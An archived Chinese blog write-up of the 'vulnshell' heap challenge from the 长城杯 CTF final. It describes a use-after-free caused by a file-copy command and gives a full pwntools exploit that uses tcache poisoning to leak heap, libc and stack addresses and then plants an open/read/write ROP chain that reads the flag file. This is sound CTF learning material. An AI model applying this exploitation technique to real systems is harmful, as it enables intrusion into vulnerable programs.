---
title: 长城杯final
author: abf1ag
blog_name: ABf1ag's blog
blog_url: https://abf1ag.github.io/
source_url: https://abf1ag.github.io/2021/10/14/chang-cheng-bei-final
published_at: '2021-10-14'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags: []
summary: 一道正常的堆题，当时决赛没有做出来，赛后多亏darry👴的提醒，让我茅塞顿开。 其实对于有tcache存在的libc版本，将堆申请到栈上都是挺容易的，因为不需要对chunk的头做检查（libc-2.23只需要在栈上提前布置好chunk头就行）。因此，除了打freehook和mallochook，我们也可以将堆申请到栈上...
license: 版权归原作者所有
content_hash: sha256:3e344392e06267b2b52b2c9b5c5e32cd0dd758dfabe7a3795baf5ce43b1b5ac4
---

> **原文标题**：长城杯final
> **作者 / 博客**：abf1ag（[ABf1ag's blog](https://abf1ag.github.io/)）
> **原文链接**：<https://abf1ag.github.io/2021/10/14/chang-cheng-bei-final>
> **发布日期**：2021-10-14 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### 长城杯final

### vulnshell

一道正常的堆题，当时决赛没有做出来，赛后多亏darry👴的提醒，让我茅塞顿开。

其实对于有tcache存在的libc版本，将堆申请到栈上都是挺容易的，因为不需要对chunk的头做检查（libc-2.23只需要在栈上提前布置好chunk头就行）。因此，除了打free_hook和malloc_hook，我们也可以将堆申请到栈上来构造我们的rop然后执行。只不过我们需要先得到栈的地址，environ在其中起到很关键的作用。

这个题漏洞点就在于cp操作中，复制了原来的chunk造成了两个指针指向同一个chunk，造成uaf漏洞。

![image-20211014170510192](https://le1a-1308465514.cos.ap-shanghai.myqcloud.com/2023/02/07/88f918b4acfd5.png)

exp如下：

```
from pwn import *
io=process('./vuln')
elf=ELF('./vuln')
libc=elf.libc
context.log_level='debug'
context.arch='amd64'

def cmd(cmd):
	io.sendlineafter('root@Vshell# ',cmd)

def exp():
	cmd('touch 0')
	cmd('touch a')
	cmd('vi 0')
	io.sendlineafter('Data: ','a'*0xf7)
	cmd('vi a')
	io.sendlineafter('Data: ','a'*0xf7)
	cmd('cp a b')
	cmd('rm 0')
	cmd('rm a')
	cmd('cat b')
	heap_base=u64(io.recv(6).ljust(8,'\x00'))-0x310
	print('heap_base',hex(heap_base))
	#gdb.attach(io)
	cmd('vi b')
	io.sendlineafter('Data: ',p64(heap_base))
	cmd('touch c')
	cmd('vi c')
	io.sendlineafter('Data: ','a'*0xf7)
	cmd('touch d')
	cmd('vi d')
	payload='\x00'*2*9+'\x00\x00'
	payload=payload.ljust(0xf0,'\x00')
	io.sendafter('Data: ',payload)#tcache
	cmd('touch e')
	cmd('touch g')
	cmd('vi e')
	io.sendafter('Data: ','\x00'*0xa0)
	cmd('vi g')
	io.sendafter('Data: ','\x00'*0xa0)
	cmd('cp e f')
	cmd('vi d')
	payload='\x00'*2*11+'\x07\x00'
	#payload=payload.ljust(0xf0,'\x00')
	io.sendafter('Data: ',payload)#tcache
	cmd('rm f')
	cmd('cat e')
	malloc_hook=u64(io.recvuntil('\x7f')[-6:].ljust(8,'\x00'))-96-16
	libc_base=malloc_hook-libc.symbols['__malloc_hook']
	print('libc_base',hex(libc_base))
	system=libc_base+libc.symbols['system']
	free_hook=libc_base+libc.symbols['__free_hook']
	environ=libc_base+libc.symbols['_environ']

	cmd('vi d')
	payload='\x00'*2*11+'\x00\x00'
	#payload=payload.ljust(0xf0,'\x00')
	io.sendafter('Data: ',payload)#tcache
	cmd('cp g z')
	cmd('rm g')
	cmd('vi d')
	payload='\x00'*2*11+'\x02\x00'
	io.sendafter('Data: ',payload)#tcache
	cmd('vi z')
	io.sendafter('Data: ',p64(environ-0xa0)+'\x00'*0x98)
	cmd('touch g')
	cmd('vi g')
	io.sendafter('Data: ','\x00'*0xa0)
	cmd('rm b')
	cmd('touch 1')
	cmd('vi 1')
	io.sendafter('Data: ','a'*0xa0)
	cmd('cat 1')
	stack=u64(io.recvuntil('\x7f')[-6:].ljust(8,'\x00'))
	stack=stack-0x100
	print('stack',hex(stack))
	cmd('rm g')
	cmd('vi d')
	payload='\x00'*2*11+'\x02\x00'
	#payload=payload.ljust(0xf0,'\x00')
	io.sendafter('Data: ',payload)#tcache
	cmd('vi z')
	io.sendafter('Data: ',p64(stack)+'\x00'*0x98)
	cmd('touch g')
	cmd('vi g')
	io.sendafter('Data: ','a'*0xa0)
	cmd('rm d')
	cmd('touch 2')
	cmd('vi 2')
	payload=[libc.search(asm('pop rdi\nret')).next()+libc_base,
		stack+0x80,
		libc.search(asm('pop rsi\nret')).next()+libc_base,
		0,
		libc.symbols['open']+libc_base,
		libc.search(asm('pop rdi\nret')).next()+libc_base,
		3,
		libc.search(asm('pop rsi\nret')).next()+libc_base,
		stack+0x80,
		0x000000000011c371+libc_base,
		0x30,
		0,
		libc.symbols['read']+libc_base,
		libc.search(asm('pop rdi\nret')).next()+libc_base,
		1,
		libc.symbols['write']+libc_base,
		'./flag\x00\x00',
		0,
		0,
		0]

	io.sendafter('Data: ',flat(payload))
	cmd('exit')
	io.interactive()
exp()
```
